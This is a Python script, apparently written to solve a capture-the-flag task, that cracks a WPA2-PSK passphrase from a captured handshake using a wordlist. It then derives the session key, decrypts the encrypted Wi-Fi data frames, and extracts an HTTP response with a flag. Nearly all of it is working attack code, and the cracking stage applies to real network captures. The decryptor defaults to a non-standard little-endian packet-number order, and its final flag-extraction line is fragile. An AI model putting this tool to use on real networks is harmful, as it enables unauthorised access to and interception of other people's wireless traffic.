#!/usr/bin/env python3
"""
WPA2-PSK handshake cracker + CCMP decryptor, minimal dependencies.

Stage 1 (crack the passphrase) uses ONLY the Python standard library:
    hashlib (PBKDF2 + SHA1), hmac, struct.
Stage 2 (decrypt the data frames) needs AES, which is NOT in the stdlib,
so it uses one function from `cryptography`. That is the only third-party import.

Usage:
    python3 wpa_solver.py handshake.pcap wordlist.txt
"""
import sys, struct, hmac, hashlib
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes  # AES only


# ---------- tiny pcap reader (linktype 127 = radiotap + 802.11) ----------
def read_pcap(path):
    d = open(path, "rb").read()
    assert d[:4] in (b"\xd4\xc3\xb2\xa1", b"\xa1\xb2\xc3\xd4"), "not a pcap"
    off, frames = 24, []
    while off + 16 <= len(d):
        _, _, incl, _ = struct.unpack("<IIII", d[off:off + 16])
        off += 16
        frames.append(d[off:off + incl])
        off += incl
    return frames

def dot11(frame):                       # strip the radiotap header
    return frame[struct.unpack("<H", frame[2:4])[0]:]

def is_data(f):   fc = struct.unpack("<H", f[:2])[0]; return (fc >> 2) & 3 == 2
def is_qos(f):    return (struct.unpack("<H", f[:2])[0] >> 4) & 0x8
def mac_hdr_len(f): return 24 + (2 if is_qos(f) else 0)


# ---------- extract the handshake parameters ----------
def extract_handshake(frames):
    ssid = ap = cl = anonce = snonce = m2 = m2_mic = None
    for f in frames:
        d = dot11(f)
        fc = struct.unpack("<H", d[:2])[0]
        typ, sub = (fc >> 2) & 3, (fc >> 4) & 0xf
        if typ == 0 and sub == 8 and ssid is None:          # beacon -> SSID
            tp = d[24 + 12:]; i = 0
            while i + 2 <= len(tp):
                t, l = tp[i], tp[i + 1]
                if t == 0: ssid = tp[i + 2:i + 2 + l]; break
                i += 2 + l
        if is_data(d) and b"\x88\x8e" in d[:mac_hdr_len(d) + 10]:  # EAPOL
            e = d[mac_hdr_len(d) + 8:]
            body = e[4:]
            ki = struct.unpack(">H", body[1:3])[0]
            nonce, mic = body[13:45], body[77:93]
            if not (ki & 0x100):                 # M1 (no MIC, from AP): ANonce
                anonce = nonce; ap = d[10:16]; cl = d[4:10]
            elif ki & 0x100 and not (ki & 0x40) and m2 is None:  # first M2 only
                snonce, m2, m2_mic = nonce, e, mic
    return ssid, ap, cl, anonce, snonce, m2, m2_mic


# ---------- WPA key hierarchy (pure stdlib) ----------
def prf512(pmk, label, data):
    out, i = b"", 0
    while len(out) < 64:
        out += hmac.new(pmk, label + b"\x00" + data + bytes([i]), hashlib.sha1).digest()
        i += 1
    return out[:64]

def ptk_for(passphrase, ssid, ap, cl, anonce, snonce):
    pmk = hashlib.pbkdf2_hmac("sha1", passphrase, ssid, 4096, 32)
    b = min(ap, cl) + max(ap, cl) + min(anonce, snonce) + max(anonce, snonce)
    return prf512(pmk, b"Pairwise key expansion", b)

def crack(frames, wordlist):
    ssid, ap, cl, anonce, snonce, m2, mic = extract_handshake(frames)
    m2_zeroed = bytearray(m2); m2_zeroed[4 + 77:4 + 77 + 16] = b"\x00" * 16
    for line in open(wordlist, "rb"):
        pw = line.rstrip(b"\r\n")
        if not pw: continue
        ptk = ptk_for(pw, ssid, ap, cl, anonce, snonce)
        test = hmac.new(ptk[:16], bytes(m2_zeroed), hashlib.sha1).digest()[:16]  # KCK
        if test == mic:
            return pw.decode(), ssid, ptk
    return None, ssid, None


# ---------- CCMP decryption (needs AES) ----------
# NOTE: standard CCMP builds the nonce with the packet number big-endian.
# This particular capture uses little-endian PN, so `pn_little=True` is needed
# here and stock Wireshark's wpa-pwd would NOT decrypt it.
def decrypt_frame(tk, f, pn_little=True):
    h = mac_hdr_len(f)
    a2, ccmp, data = f[10:16], f[h:h + 8], f[h + 8:]
    pn = bytes([ccmp[0], ccmp[1], ccmp[4], ccmp[5], ccmp[6], ccmp[7]])
    if not pn_little:
        pn = pn[::-1]
    ctr0 = bytes([1]) + bytes([0]) + a2 + pn + b"\x00\x01"   # AES-CTR block 1
    dec = Cipher(algorithms.AES(tk), modes.CTR(ctr0)).decryptor()
    return dec.update(data[:-8]) + dec.finalize()            # drop 8-byte MIC


def recover_http(frames, tk):
    seg = {}
    for f in map(dot11, frames):
        if not is_data(f) or not (struct.unpack("<H", f[:2])[0] >> 14) & 1:
            continue                                         # skip non-protected
        pt = decrypt_frame(tk, f)
        if pt[:6] != bytes.fromhex("aaaa03000000") or pt[6:8] != b"\x08\x00":
            continue                                         # LLC/SNAP + IPv4
        ip = pt[8:]; ihl = (ip[0] & 0xf) * 4; total = struct.unpack(">H", ip[2:4])[0]
        if ip[9] != 6: continue                              # TCP only
        tcp = ip[ihl:total]; doff = (tcp[12] >> 4) * 4
        payload = tcp[doff:]
        fromDS = (struct.unpack("<H", f[:2])[0] >> 9) & 1
        if payload and fromDS:                               # server -> client
            seg[struct.unpack(">I", tcp[4:8])[0]] = payload
    return b"".join(seg[s] for s in sorted(seg))


if __name__ == "__main__":
    pcap, words = sys.argv[1], sys.argv[2]
    frames = read_pcap(pcap)
    pw, ssid, ptk = crack(frames, words)
    if not pw:
        print("passphrase not found"); sys.exit(1)
    print("SSID:       ", ssid.decode())
    print("passphrase: ", pw)
    tk = ptk[32:48]                                          # CCMP temporal key
    stream = recover_http(frames, tk)
    text = stream.decode("latin1")
    i = text.find("HTTP/")
    print("\n--- decrypted HTTP response ---")
    flag = "".join(filter(lambda x: x.startswith("FLAG="), (text[i:i + 300] if i >= 0 else []).splitlines() ))
    print(flag if flag else "(no HTTP found)")
